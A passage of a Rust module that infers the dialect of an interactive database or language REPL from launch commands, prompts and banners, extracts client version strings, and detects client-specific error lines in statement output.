//! REPL dialect inference, statement error / result detection and statement-level risk
//! assessment for Smart REPL Blocks (mysql / psql / sqlplus / sqlcmd / sqlite3 / clickhouse /
//! duckdb / redis-cli / mongosh / python / node running inside the unified PTY).
//!
//! Everything in this module is a pure function so it can be unit tested without a PTY.
//! The risk engine only governs AI / Copilot / MCP issued statements; manual operator input is
//! never intercepted.

use crate::ai::{AiEngine, RiskLevel};

/// Interactive client dialect running in the foreground of a unified PTY session.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ReplDialect {
    MySql,
    Postgres,
    Oracle,
    SqlServer,
    Sqlite,
    ClickHouse,
    DuckDb,
    Redis,
    Mongo,
    Python,
    Node,
    Generic,
}

impl ReplDialect {
    pub const ALL: [ReplDialect; 12] = [
        ReplDialect::MySql,
        ReplDialect::Postgres,
        ReplDialect::Oracle,
        ReplDialect::SqlServer,
        ReplDialect::Sqlite,
        ReplDialect::ClickHouse,
        ReplDialect::DuckDb,
        ReplDialect::Redis,
        ReplDialect::Mongo,
        ReplDialect::Python,
        ReplDialect::Node,
        ReplDialect::Generic,
    ];

    /// Stable lowercase identifier used across the IPC boundary.
    pub fn as_str(&self) -> &'static str {
        match self {
            ReplDialect::MySql => "mysql",
            ReplDialect::Postgres => "postgres",
            ReplDialect::Oracle => "oracle",
            ReplDialect::SqlServer => "sqlserver",
            ReplDialect::Sqlite => "sqlite",
            ReplDialect::ClickHouse => "clickhouse",
            ReplDialect::DuckDb => "duckdb",
            ReplDialect::Redis => "redis",
            ReplDialect::Mongo => "mongo",
            ReplDialect::Python => "python",
            ReplDialect::Node => "node",
            ReplDialect::Generic => "generic",
        }
    }

    /// Parses a dialect identifier (canonical names plus common aliases, optionally prefixed
    /// with `dialect:`). Returns `None` for unknown names and for `shell`.
    #[allow(clippy::should_implement_trait)]
    pub fn from_str(s: &str) -> Option<ReplDialect> {
        let lower = s.trim().to_ascii_lowercase();
        let name = lower.strip_prefix("dialect:").unwrap_or(&lower).trim();
        let d = match name {
            "mysql" | "mariadb" | "obclient" | "mysqlsh" | "tidb" | "oceanbase" | "sql" => ReplDialect::MySql,
            "postgres" | "postgresql" | "psql" | "pg" | "gsql" | "gaussdb" | "opengauss" | "kingbase"
            | "ksql" | "vsql" => ReplDialect::Postgres,
            "oracle" | "sqlplus" | "sql*plus" | "dm" | "dameng" | "disql" | "dmsql" | "rman" => {
                ReplDialect::Oracle
            }
            "sqlserver" | "mssql" | "sqlcmd" | "tsql" | "t-sql" => ReplDialect::SqlServer,
            "sqlite" | "sqlite3" => ReplDialect::Sqlite,
            "clickhouse" | "clickhouse-client" => ReplDialect::ClickHouse,
            "duckdb" => ReplDialect::DuckDb,
            "redis" | "redis-cli" | "valkey" | "valkey-cli" | "keydb" | "keydb-cli" => ReplDialect::Redis,
            "mongo" | "mongodb" | "mongosh" => ReplDialect::Mongo,
            "python" | "python3" | "ipython" | "py" => ReplDialect::Python,
            "node" | "nodejs" | "node.js" | "javascript" | "js" | "deno" | "bun" => ReplDialect::Node,
            "generic" => ReplDialect::Generic,
            _ => return None,
        };
        Some(d)
    }

    /// True for SQL database clients.
    pub fn is_sql(&self) -> bool {
        matches!(
            self,
            ReplDialect::MySql
                | ReplDialect::Postgres
                | ReplDialect::Oracle
                | ReplDialect::SqlServer
                | ReplDialect::Sqlite
                | ReplDialect::ClickHouse
                | ReplDialect::DuckDb
        )
    }

    /// True for every concrete interactive client (anything except `Generic`).
    pub fn is_repl(&self) -> bool {
        !matches!(self, ReplDialect::Generic)
    }

    /// Human readable product name (language neutral, used inside LLM prompts).
    pub fn display_name(&self) -> &'static str {
        match self {
            ReplDialect::MySql => "MySQL / MariaDB client (mysql>)",
            ReplDialect::Postgres => "PostgreSQL psql",
            ReplDialect::Oracle => "Oracle SQL*Plus / DM disql (SQL>)",
            ReplDialect::SqlServer => "SQL Server sqlcmd",
            ReplDialect::Sqlite => "SQLite (sqlite3)",
            ReplDialect::ClickHouse => "ClickHouse client",
            ReplDialect::DuckDb => "DuckDB CLI",
            ReplDialect::Redis => "Redis CLI (redis-cli)",
            ReplDialect::Mongo => "MongoDB Shell (mongosh)",
            ReplDialect::Python => "Python REPL",
            ReplDialect::Node => "Node.js REPL",
            ReplDialect::Generic => "Generic interactive program",
        }
    }
}

// =====================================================================================
// Dialect inference
// =====================================================================================

/// Infers the REPL dialect from the launching command line (wrappers such as `sudo`, `env`,
/// `docker exec`, `kubectl exec` are peeled), the current prompt line and the banner text.
pub fn infer_dialect(launch_command: &str, prompt: &str, banner: &str) -> ReplDialect {
    if let Some(d) = dialect_from_launch_command(launch_command) {
        return d;
    }
    if let Some(d) = dialect_from_prompt(prompt) {
        return d;
    }
    // A bare `name>` prompt is only treated as mongosh when the banner confirms it.
    let last_prompt_line = prompt
        .lines()
        .rev()
        .find(|l| !l.trim().is_empty())
        .map(str::trim)
        .unwrap_or("");
    if is_bare_identifier_prompt(last_prompt_line) && banner_mentions_mongo(banner) {
        return ReplDialect::Mongo;
    }
    // A shell-looking prompt means we are back at (or nested inside) a shell: never trust the banner.
    if last_prompt_line.ends_with('$') || last_prompt_line.ends_with('#') || last_prompt_line.ends_with('%') {
        return ReplDialect::Generic;
    }
    if let Some(d) = dialect_from_banner(banner) {
        return d;
    }
    ReplDialect::Generic
}

fn banner_mentions_mongo(banner: &str) -> bool {
    let l = banner.to_ascii_lowercase();
    l.contains("mongodb") || l.contains("mongosh")
}

/// Returns the dialect implied by the launcher binary (after peeling wrappers), if any.
pub fn dialect_from_launch_command(launch_command: &str) -> Option<ReplDialect> {
    dialect_from_launch_command_depth(launch_command, 0)
}

fn dialect_from_launch_command_depth(launch_command: &str, depth: usize) -> Option<ReplDialect> {
    if depth > 4 {
        return None;
    }
    let seg = last_command_segment(launch_command);
    let words = shell_words(&seg);
    dialect_from_words(&words, depth)
}

/// Splits a command line on top-level `;`, `|`, `&` separators and returns the last segment.
fn last_command_segment(cmd: &str) -> String {
    let mut segments: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    for c in cmd.chars() {
        match quote {
            Some(q) => {
                cur.push(c);
                if c == q {
                    quote = None;
                }
            }
            None => match c {
                '\'' | '"' => {
                    quote = Some(c);
                    cur.push(c);
                }
                ';' | '|' | '&' | '\n' => {
                    if !cur.trim().is_empty() {
                        segments.push(cur.trim().to_string());
                    }
                    cur.clear();
                }
                _ => cur.push(c),
            },
        }
    }
    if !cur.trim().is_empty() {
        segments.push(cur.trim().to_string());
    }
    segments.pop().unwrap_or_default()
}

/// Minimal POSIX-like word splitter honoring single and double quotes.
fn shell_words(s: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut cur = String::new();
    let mut has_word = false;
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\'' => {
                has_word = true;
                for nc in chars.by_ref() {
                    if nc == '\'' {
                        break;
                    }
                    cur.push(nc);
                }
            }
            '"' => {
                has_word = true;
                while let Some(nc) = chars.next() {
                    if nc == '\\' {
                        // POSIX: inside double quotes a backslash only escapes $ ` " \ and newline
                        // (keeps Windows paths like "C:\Program Files\..." intact)
                        match chars.peek().copied() {
                            Some(esc) if matches!(esc, '$' | '`' | '"' | '\\' | '\n') => {
                                chars.next();
                                cur.push(esc);
                            }
                            _ => cur.push('\\'),
                        }
                        continue;
                    }
                    if nc == '"' {
                        break;
                    }
                    cur.push(nc);
                }
            }
            c if c.is_whitespace() => {
                if has_word {
                    words.push(std::mem::take(&mut cur));
                    has_word = false;
                }
            }
            _ => {
                has_word = true;
                cur.push(c);
            }
        }
    }
    if has_word {
        words.push(cur);
    }
    words
}

fn binary_basename(word: &str) -> String {
    let base = word.rsplit(['/', '\\']).next().unwrap_or(word);
    let lower = base.to_ascii_lowercase();
    lower.strip_suffix(".exe").map(str::to_string).unwrap_or(lower)
}

fn is_env_assignment(word: &str) -> bool {
    match word.find('=') {
        Some(pos) if pos > 0 => word[..pos]
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_')
            && !word.starts_with('-'),
        _ => false,
    }
}

fn dialect_from_words(words: &[String], depth: usize) -> Option<ReplDialect> {
    let mut i = 0;
    while i < words.len() {
        let w = words[i].as_str();
        if is_env_assignment(w) {
            i += 1;
            continue;
        }
        let base = binary_basename(w);
        match base.as_str() {
            "sudo" | "doas" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].clone();
                    i += 1;
                    if matches!(
                        flag.as_str(),
                        "-u" | "-g" | "-C" | "-D" | "-h" | "-p" | "-r" | "-t" | "-U" | "-T"
                    ) && i < words.len()
                    {
                        i += 1;
                    }
                }
                continue;
            }
            "env" => {
                i += 1;
                while i < words.len() && (words[i].starts_with('-') || is_env_assignment(&words[i])) {
                    let flag = words[i].clone();
                    i += 1;
                    if matches!(flag.as_str(), "-u" | "-C" | "-S") && i < words.len() {
                        i += 1;
                    }
                }
                continue;
            }
            "exec" | "nohup" | "time" | "command" | "nice" | "ionice" | "stdbuf" | "winpty" | "rlwrap"
            | "unbuffer" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].clone();
                    i += 1;
                    if matches!(flag.as_str(), "-n" | "-c" | "-o" | "-e") && i < words.len() {
                        i += 1;
                    }
                }
                continue;
            }
            "sh" | "bash" | "zsh" | "ash" | "dash" | "ksh" => {
                // `sh -c "<inner command>"`
                let mut j = i + 1;
                while j < words.len() && words[j].starts_with('-') {
                    let flag = words[j].as_str();
                    if flag.ends_with('c') && !flag.starts_with("--") {
                        return words
                            .get(j + 1)
                            .and_then(|inner| dialect_from_launch_command_depth(inner, depth + 1));
                    }
                    j += 1;
                }
                return None;
            }
            "docker" | "podman" | "nerdctl" | "docker-compose" | "podman-compose" => {
                return container_inner_dialect(words, i, depth);
            }
            "kubectl" | "oc" => {
                return kubectl_inner_dialect(words, i, depth);
            }
            _ => {
                return dialect_from_binary(&base, words.get(i + 1).map(|s| s.as_str()));
            }
        }
    }
    None
}

fn container_inner_dialect(words: &[String], start: usize, depth: usize) -> Option<ReplDialect> {
    let tool = binary_basename(&words[start]);
    let mut j = start + 1;
    // Global flags before the sub-command (e.g. `docker -H tcp://x exec`)
    while j < words.len() && words[j].starts_with('-') {
        let flag = words[j].as_str();
        j += 1;
        if matches!(flag, "-H" | "--host" | "--context" | "-c" | "--config" | "-l" | "--log-level")
            && j < words.len()
        {
            j += 1;
        }
    }
    if !tool.ends_with("-compose") && words.get(j).map(|s| s.as_str()) == Some("compose") {
        j += 1;
        while j < words.len() && words[j].starts_with('-') {
            let flag = words[j].as_str();
            j += 1;
            if matches!(flag, "-f" | "--file" | "-p" | "--project-name" | "--env-file" | "--profile")
                && j < words.len()
            {
                j += 1;
            }
        }
    }
    let sub = words.get(j)?.as_str();
    if sub != "exec" && sub != "run" {
        return None;
    }
    j += 1;
    let flags_with_arg: &[&str] = &[
        "-e", "--env", "--env-file", "-u", "--user", "-w", "--workdir", "-v", "--volume", "-p",
        "--publish", "--name", "--network", "--net", "--entrypoint", "-h", "--hostname", "--mount",
        "-l", "--label", "--add-host", "--cpus", "-m", "--memory", "--restart", "--platform", "--pull",
        "--dns", "--device", "--gpus", "--ulimit", "--log-driver", "--log-opt", "--cap-add",
        "--cap-drop", "--security-opt", "--tmpfs", "--link", "--ipc", "--pid", "--runtime",
        "--shm-size", "--stop-signal", "--detach-keys", "--index",
    ];
    let mut entrypoint: Option<String> = None;
    while j < words.len() && words[j].starts_with('-') {
        let flag = words[j].clone();
        j += 1;
        if let Some(v) = flag.strip_prefix("--entrypoint=") {
            entrypoint = Some(v.to_string());
            continue;
        }
        if flags_with_arg.contains(&flag.as_str()) && j < words.len() {
            if flag == "--entrypoint" {
                entrypoint = Some(words[j].clone());
            }
            j += 1;
        }
    }
    // Container / image / service name
    if j >= words.len() {
        return None;
    }
    let rest = &words[j + 1..];
    if !rest.is_empty() {
        return dialect_from_words(rest, depth + 1);
    }
    entrypoint.and_then(|ep| dialect_from_binary(&binary_basename(&ep), None))
}

fn kubectl_inner_dialect(words: &[String], start: usize, depth: usize) -> Option<ReplDialect> {
    if let Some(pos) = words[start..].iter().position(|w| w == "--") {
        let rest = &words[start + pos + 1..];
        return dialect_from_words(rest, depth + 1);
    }
    // Legacy syntax: `kubectl exec -it pod mysql`
    let mut j = start + 1;
    while j < words.len() && words[j] != "exec" {
        j += 1;
    }
    if j >= words.len() {
        return None;
    }
    j += 1;
    while j < words.len() && words[j].starts_with('-') {
        let flag = words[j].as_str();
        j += 1;
        if matches!(flag, "-n" | "--namespace" | "-c" | "--container" | "--context" | "--kubeconfig")
            && j < words.len()
        {
            j += 1;
        }
    }
    if j >= words.len() {
        return None;
    }
    let rest = &words[j + 1..];
    if rest.is_empty() {
        return None;
    }
    dialect_from_words(rest, depth + 1)
}

fn dialect_from_binary(base: &str, next: Option<&str>) -> Option<ReplDialect> {
    let d = match base {
        "mysql" | "mariadb" | "obclient" | "mysqlsh" => ReplDialect::MySql,
        "psql" | "gsql" | "ksql" | "vsql" => ReplDialect::Postgres,
        "sqlplus" | "rman" | "disql" | "dmsql" => ReplDialect::Oracle,
        "sqlcmd" | "isql" => ReplDialect::SqlServer,
        "sqlite3" | "sqlite" => ReplDialect::Sqlite,
        "clickhouse-client" => ReplDialect::ClickHouse,
        "clickhouse" => match next {
            Some("client") | Some("local") => ReplDialect::ClickHouse,
            _ => return None,
        },
        "duckdb" => ReplDialect::DuckDb,
        "redis-cli" | "valkey-cli" | "keydb-cli" => ReplDialect::Redis,
        "mongo" | "mongosh" => ReplDialect::Mongo,
        "ipython" | "ipython3" | "bpython" | "ptpython" | "py" => ReplDialect::Python,
        "node" | "nodejs" | "deno" | "bun" | "ts-node" => ReplDialect::Node,
        b if b.starts_with("python")
            && b["python".len()..].chars().all(|c| c.is_ascii_digit() || c == '.' || c == 'w') =>
        {
            ReplDialect::Python
        }
        _ => return None,
    };
    Some(d)
}

fn is_ident_char(c: char) -> bool {
    c.is_alphanumeric() || c == '_' || c == '-' || c == '.'
}

fn is_bare_identifier_prompt(line: &str) -> bool {
    match line.strip_suffix('>') {
        Some(head) => !head.is_empty() && head.chars().all(is_ident_char),
        None => false,
    }
}

/// Detects the dialect from the shape of the prompt line (last non-empty line of `prompt`).
pub fn dialect_from_prompt(prompt: &str) -> Option<ReplDialect> {
    let line = prompt.lines().rev().find(|l| !l.trim().is_empty())?.trim();
    let lower = line.to_ascii_lowercase();

    // Python / IPython
    if line.starts_with(">>>") {
        return Some(ReplDialect::Python);
    }
    if line.starts_with("In [") && line.contains("]:") {
        return Some(ReplDialect::Python);
    }
    // MySQL / MariaDB / OceanBase / MySQL Shell
    if lower.starts_with("mysql>")
        || lower.starts_with("mysql [")
        || (lower.starts_with("mariadb [") && lower.contains("]>"))
        || lower.starts_with("mariadb>")
        || (lower.starts_with("obclient") && lower.contains('>'))
        || (lower.starts_with("mysql ") && lower.contains(" sql >"))
    {
        return Some(ReplDialect::MySql);
    }
    // Oracle SQL*Plus / DM disql / RMAN
    if line == "SQL>" || line.starts_with("SQL> ") || line == "RMAN>" || line.starts_with("RMAN> ") {
        return Some(ReplDialect::Oracle);
    }
    if lower.starts_with("sqlite>") {
        return Some(ReplDialect::Sqlite);
    }
    if line.ends_with(":)") || line.contains(" :) ") {
        return Some(ReplDialect::ClickHouse);
    }
    if line == "D" {
        return Some(ReplDialect::DuckDb);
    }
    if line == ">" || line.starts_with("> ") {
        return Some(ReplDialect::Node);
    }

    let gt = line.find('>');
    // SQL Server sqlcmd: `1>`, `2>`
    if let Some(p) = gt {
        let head = &line[..p];
        if !head.is_empty() && head.chars().all(|c| c.is_ascii_digit()) {
            return Some(ReplDialect::SqlServer);
        }
    }
    // Redis: `127.0.0.1:6379>`, `127.0.0.1:6379[2]>`, `not connected>`
    if let Some(p) = gt {
        let mut head = &line[..p];
        if head == "not connected" {
            return Some(ReplDialect::Redis);
        }
        if head.ends_with(']') {
            if let Some(b) = head.rfind('[') {
                head = &head[..b];
            }
        }
        if let Some(colon) = head.rfind(':') {
            let port = &head[colon + 1..];
            let host = &head[..colon];
            if !port.is_empty()
                && port.chars().all(|c| c.is_ascii_digit())
                && !host.is_empty()
                && !host.contains(char::is_whitespace)
            {
                return Some(ReplDialect::Redis);
            }
        }
    }
    // PostgreSQL psql: `db=#`, `db=>`, `db-#`, `db(#`, `db=*#` (inside transaction)
    if let Some(p) = line.find(['#', '>']) {
        let mut before = &line[..p];
        while before.ends_with('*') || before.ends_with('!') || before.ends_with('?') {
            before = &before[..before.len() - 1];
        }
        if let Some(last) = before.chars().last() {
            if matches!(last, '=' | '-' | '(' | '\'' | '"' | '$' | '^') {
                let name = &before[..before.len() - last.len_utf8()];
                if !name.is_empty() && name.chars().all(is_ident_char) {
                    return Some(ReplDialect::Postgres);
                }
            }
        }
    }
    // mongosh: `rs0:PRIMARY>`, `rs0 [direct: primary] test>`, `Atlas ... [primary] test>`, `test>`
    if let Some(p) = gt {
        let head = &line[..p];
        let head_lower = head.to_ascii_lowercase();
        if head_lower.contains("[direct:")
            || head_lower.contains("[primary]")
            || head_lower.contains("[secondary]")
            || head_lower.contains("[mongos]")
        {
            return Some(ReplDialect::Mongo);
        }
        if let Some(colon) = head.rfind(':') {
            let role = &head[colon + 1..];
            if matches!(
                role,
                "PRIMARY" | "SECONDARY" | "ARBITER" | "RECOVERING" | "STARTUP2" | "OTHER"
            ) {
                return Some(ReplDialect::Mongo);
            }
        }
        if p == line.len() - 1 && matches!(head, "test" | "admin" | "local" | "config") {
            return Some(ReplDialect::Mongo);
        }
    }
    None
}

/// Detects the dialect from client banner text printed at startup.
pub fn dialect_from_banner(banner: &str) -> Option<ReplDialect> {
    let l = banner.to_ascii_lowercase();
    if l.contains("clickhouse") {
        return Some(ReplDialect::ClickHouse);
    }
    if l.contains("mongodb") || l.contains("mongosh") {
        return Some(ReplDialect::Mongo);
    }
    if l.contains("sql*plus") {
        return Some(ReplDialect::Oracle);
    }
    if l.contains("postgresql") || l.contains("psql (") {
        return Some(ReplDialect::Postgres);
    }
    if l.contains("mariadb")
        || l.contains("mysql monitor")
        || l.contains("server version")
        || l.contains("mysql shell")
    {
        return Some(ReplDialect::MySql);
    }
    if l.contains("sqlite version") || l.contains("enter \".help\" for usage hints") && l.contains("sqlite") {
        return Some(ReplDialect::Sqlite);
    }
    if l.contains("duckdb") {
        return Some(ReplDialect::DuckDb);
    }
    if l.contains("python 3") || l.contains("python 2") || l.contains("ipython") {
        return Some(ReplDialect::Python);
    }
    if l.contains("welcome to node.js") || l.contains("deno ") && l.contains("repl") {
        return Some(ReplDialect::Node);
    }
    if l.contains("sql server") || l.contains("sqlcmd") {
        return Some(ReplDialect::SqlServer);
    }
    if l.contains("oracle") || l.contains("disql") {
        return Some(ReplDialect::Oracle);
    }
    if l.contains("redis") {
        return Some(ReplDialect::Redis);
    }
    None
}

// =====================================================================================
// Banner version extraction
// =====================================================================================

/// Extracts a short product + version label from a client banner, e.g. `MySQL 8.0.36`,
/// `MariaDB 10.11.6`, `psql 15.4`, `SQL*Plus 19.0.0.0.0`, `Python 3.11.4`, `Node.js v20.11.0`.
pub fn extract_banner_version(banner: &str) -> Option<String> {
    let lower = banner.to_ascii_lowercase();

    if let Some(pos) = lower.find("server version:") {
        let tail = banner[pos + "server version:".len()..].trim_start();
        let token: String = tail.chars().take_while(|c| !c.is_whitespace()).collect();
        let token_lower = token.to_ascii_lowercase();
        if token_lower.contains("mariadb") || lower.contains("mariadb") {
            let mut core = token.as_str();
            if let Some(stripped) = core.strip_prefix("5.5.5-") {
                core = stripped;
            }
            let ver = leading_version(core)?;
            return Some(format!("MariaDB {}", ver));
        }
        if lower.contains("clickhouse") {
            let ver = leading_version(&token)?;
            return Some(format!("ClickHouse {}", ver));
        }
        let ver = leading_version(&token)?;
        return Some(format!("MySQL {}", ver));
    }
    if let Some(v) = version_after(banner, "MySQL Shell") {
        return Some(format!("MySQL Shell {}", v));
    }
    if let Some(v) = version_after(banner, "psql (PostgreSQL)") {
        return Some(format!("psql {}", v));
    }
    if let Some(v) = version_after(banner, "psql (") {
        return Some(format!("psql {}", v));
    }
    if let Some(v) = version_after(banner, "SQL*Plus: Release") {
        return Some(format!("SQL*Plus {}", v));
    }
    if let Some(v) = version_after(banner, "ClickHouse client version") {
        return Some(format!("ClickHouse {}", v));
    }
    if let Some(v) = version_after(banner, "ClickHouse server version") {
        return Some(format!("ClickHouse {}", v));
    }
    if let Some(v) = version_after(banner, "Using MongoDB:") {
        return Some(format!("MongoDB {}", v));
    }
    if let Some(v) = version_after(banner, "Using Mongosh:") {
        return Some(format!("mongosh {}", v));
    }
    if let Some(v) = version_after(banner, "MongoDB shell version") {
        return Some(format!("MongoDB {}", v));
    }
    if let Some(v) = version_after(banner, "SQLite version") {
        return Some(format!("SQLite {}", v));
    }
    if let Some(v) = version_after(banner, "DuckDB") {
        return Some(format!("DuckDB v{}", v));
    }
    if let Some(v) = version_after(banner, "redis-cli") {
        return Some(format!("redis-cli {}", v));
    }
    if let Some(v) = version_after(banner, "Redis server v=") {
        return Some(format!("Redis {}", v));
    }
    if let Some(v) = version_after(banner, "Welcome to Node.js") {
        return Some(format!("Node.js v{}", v));
    }
    if let Some(v) = version_after(banner, "Deno") {
        return Some(format!("Deno {}", v));
    }
    if let Some(v) = version_after(banner, "IPython") {
        return Some(format!("IPython {}", v));
    }
    if let Some(v) = version_after(banner, "Python") {
        return Some(format!("Python {}", v));
    }
    if let Some(v) = version_after(banner, "Microsoft SQL Server") {
        return Some(format!("SQL Server {}", v));
    }
    if let Some(v) = version_after(banner, "Oracle Database") {
        return Some(format!("Oracle {}", v));
    }
    None
}

/// Takes the leading `[0-9.]+` run of `s` (trailing dots removed). Requires a leading digit.
fn leading_version(s: &str) -> Option<String> {
    let v: String = s.chars().take_while(|c| c.is_ascii_digit() || *c == '.').collect();
    let v = v.trim_end_matches('.').to_string();
    if v.is_empty() || !v.chars().next().map(|c| c.is_ascii_digit()).unwrap_or(false) {
        None
    } else {
        Some(v)
    }
}

/// Finds `needle` (ASCII case-insensitive) and parses the version that follows it, skipping
/// spaces, an optional `v` prefix and an optional `Release` / `version` word.
fn version_after(hay: &str, needle: &str) -> Option<String> {
    let hay_lower = hay.to_ascii_lowercase();
    let needle_lower = needle.to_ascii_lowercase();
    let mut search_from = 0;
    while let Some(rel) = hay_lower[search_from..].find(&needle_lower) {
        let pos = search_from + rel + needle_lower.len();
        let mut tail = hay[pos..].trim_start();
        for word in ["release", "version"] {
            if tail.to_ascii_lowercase().starts_with(word) {
                tail = tail[word.len()..].trim_start();
            }
        }
        let tail = tail.strip_prefix(['v', 'V']).unwrap_or(tail);
        if let Some(v) = leading_version(tail) {
            if v.contains('.') || v.len() <= 3 {
                return Some(v);
            }
        }
        search_from = pos;
        if search_from >= hay_lower.len() {
            break;
        }
    }
    None
}

// =====================================================================================
// Statement error detection
// =====================================================================================

fn parse_digits(s: &str) -> (usize, &str) {
    let n = s.chars().take_while(|c| c.is_ascii_digit()).count();
    (n, &s[n..])
}

fn is_mysql_error_line(t: &str) -> bool {
    if let Some(rest) = t.strip_prefix("ERROR ") {
        let (n, rest) = parse_digits(rest);
        if n == 0 {
            return false;
        }
        if let Some(rest) = rest.strip_prefix(" (") {
            let code_len = rest.chars().take_while(|c| c.is_ascii_alphanumeric()).count();
            return code_len > 0 && rest[code_len..].starts_with(')');
        }
        return rest.starts_with(':');
    }
    false
}

fn is_postgres_error_line(t: &str) -> bool {
    t.starts_with("ERROR:")
        || t.starts_with("FATAL:")
        || t.starts_with("PANIC:")
        || t.starts_with("psql: error:")
        || t.starts_with("invalid command \\")
        || (t.starts_with("psql:") && (t.contains(" ERROR: ") || t.contains(" ERROR:  ")))
}

fn has_code_prefix(t: &str, prefix: &str, digits: usize) -> bool {
    match t.strip_prefix(prefix) {
        Some(rest) => {
            let (n, _) = parse_digits(rest);
            n == digits
        }
        None => false,
    }
}

fn is_oracle_error_line(t: &str) -> bool {
    has_code_prefix(t, "ORA-", 5)
        || has_code_prefix(t, "SP2-", 4)
        || has_code_prefix(t, "PLS-", 5)
        || has_code_prefix(t, "RMAN-", 5)
        || has_code_prefix(t, "TNS-", 5)
        || t.strip_prefix("[-")
            .map(|r| {
                let (n, rest) = parse_digits(r);
                n > 0 && rest.starts_with(']')
            })
            .unwrap_or(false)
}

fn is_sqlserver_error_line(t: &str) -> bool {
    if let Some(rest) = t.strip_prefix("Msg ") {
        let (n, rest) = parse_digits(rest);
        if n > 0 {
            if let Some(rest) = rest.strip_prefix(", Level ") {
                let (m, _) = parse_digits(rest);
                return m > 0;
            }
        }
    }
    t.starts_with("Sqlcmd: Error:")
}

fn is_sqlite_error_line(t: &str) -> bool {
    let rest = t
        .strip_prefix("Parse ")
        .or_else(|| t.strip_prefix("Runtime "))
        .unwrap_or(t);
    rest.starts_with("Error:")
        || rest.starts_with("error:")
        || rest.starts_with("error near ")
}

fn is_clickhouse_error_line(t: &str) -> bool {
    if let Some(rest) = t.strip_prefix("Code: ") {
        let (n, rest) = parse_digits(rest);
        if n > 0 && rest.starts_with('.') {
            return true;
        }
    }
    t.contains("DB::Exception") || t.starts_with("Received exception from server")
}

fn is_duckdb_error_line(t: &str) -> bool {
    if t.starts_with("Error:") {
        return true;
    }
    if let Some(pos) = t.find(" Error: ") {
        let head = &t[..pos];
        return !head.is_empty()
            && head.len() <= 40
            && head.split(' ').all(|w| {
                w.chars().next().map(|c| c.is_ascii_uppercase()).unwrap_or(false)
                    && w.chars().all(|c| c.is_ascii_alphabetic())
            });
    }
    false
}

fn is_redis_error_line(t: &str) -> bool {
    t.starts_with("(error) ") || t.starts_with("Could not connect to Redis")
}

fn is_mongo_error_line(t: &str) -> bool {
    t.contains("MongoServerError")
        || t.contains("MongoNetworkError")
        || t.contains("MongoshInvalidInputError")
        || t.contains("MongoInvalidArgumentError")
        || t.contains("MongoBulkWriteError")
        || t.starts_with("Uncaught ")
}

/// Unindented `XxxError: message` / `pkg.module.XxxException: message` / `KeyboardInterrupt`.
fn is_exception_line(raw: &str) -> bool {
    if raw.starts_with(char::is_whitespace) {
        return false;
    }
    let t = raw.trim_end();
    let (name, has_colon) = match t.find(':') {
        Some(p) => (&t[..p], true),
        None => (t, false),
    };
    if name.is_empty() || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.') {
        return false;
    }
    let last = name.rsplit('.').next().unwrap_or(name);
    let is_err_name = (last.ends_with("Error") || last.ends_with("Exception")) && last.len() > 5;
    if has_colon {
        let after = &t[name.len() + 1..];
        (is_err_name && (after.is_empty() || after.starts_with(' ')))
            || (last == "KeyboardInterrupt" && after.is_empty())
    } else {
        is_err_name || last == "KeyboardInterrupt"
    }
}

fn is_node_error_line(raw: &str, t: &str) -> bool {
    t.starts_with("Uncaught ") || t.starts_with("Thrown:") || is_exception_line(raw)
}

/// Returns the first error line of a statement's output (ANSI-stripped plain text), using
/// dialect-specific client error formats.
pub fn detect_statement_error(dialect: ReplDialect, output_plain: &str) -> Option<String> {
    let lines: Vec<&str> = output_plain.lines().collect();

    // Python: prefer the final exception line of a traceback.
    if matches!(dialect, ReplDialect::Python | ReplDialect::Generic) {
        if let Some(tb) = lines
            .iter()
            .position(|l| l.trim_start().starts_with("Traceback (most recent call last)"))
        {
            if let Some(exc) = lines[tb + 1..].iter().find(|l| is_exception_line(l)) {
                return Some(exc.trim().to_string());
            }
            return Some(lines[tb].trim().to_string());
        }
    }

    for raw in &lines {
        let raw = raw.trim_end();
        let t = raw.trim_start();
        if t.is_empty() {
            continue;
        }
        let hit = match dialect {
            ReplDialect::MySql => is_mysql_error_line(t) || t.starts_with("ERROR:"),
            ReplDialect::Postgres => is_postgres_error_line(t),
            ReplDialect::Oracle => is_oracle_error_line(t),
            ReplDialect::SqlServer => is_sqlserver_error_line(t),
            ReplDialect::Sqlite => is_sqlite_error_line(t),
            ReplDialect::ClickHouse => is_clickhouse_error_line(t),
            ReplDialect::DuckDb => is_duckdb_error_line(t),
            ReplDialect::Redis => is_redis_error_line(t),
            ReplDialect::Mongo => is_mongo_error_line(t) || is_exception_line(raw),
            ReplDialect::Python => is_exception_line(raw),
            ReplDialect::Node => is_node_error_line(raw, t),
            ReplDialect::Generic => {
                is_mysql_error_line(t)
                    || is_postgres_error_line(t)
                    || is_oracle_error_line(t)
                    || is_sqlserver_error_line(t)
                    || is_sqlite_error_line(t)
                    || is_clickhouse_error_line(t)
                    || is_redis_error_line(t)
                    || is_mongo_error_line(t)
                    || is_node_error_line(raw, t)
            }
        };
        if hit {
            return Some(t.to_string());
        }
    }
    None
}

// =====================================================================================
// Statement result summary
// =====================================================================================

fn leading_u64(s: &str) -> Option<(u64, &str)> {
    let (n, rest) = parse_digits(s);
    if n == 0 {
        return None;
    }
    s[..n].parse::<u64>().ok().map(|v| (v, rest))
}

/// Elapsed time inside the last parenthesis, e.g. `(0.01 sec)`.
fn paren_elapsed(t: &str) -> Option<String> {
    let open = t.rfind('(')?;
    let close = t[open..].find(')')? + open;
    let inner = t[open + 1..close].trim();
    let lower = inner.to_ascii_lowercase();
    if (lower.ends_with("sec") || lower.ends_with("secs") || lower.ends_with("ms") || lower.ends_with("min"))
        && inner.chars().next().map(|c| c.is_ascii_digit()).unwrap_or(false)
    {
        Some(inner.to_string())
    } else {
        None
    }
}

fn elapsed_after_marker(t: &str) -> Option<String> {
    let pos = t.find("Elapsed:")?;
    let v = t[pos + "Elapsed:".len()..].trim().trim_end_matches('.').trim();
    if v.is_empty() { None } else { Some(v.to_string()) }
}

/// Summarizes the row count and elapsed time of a statement result, e.g.
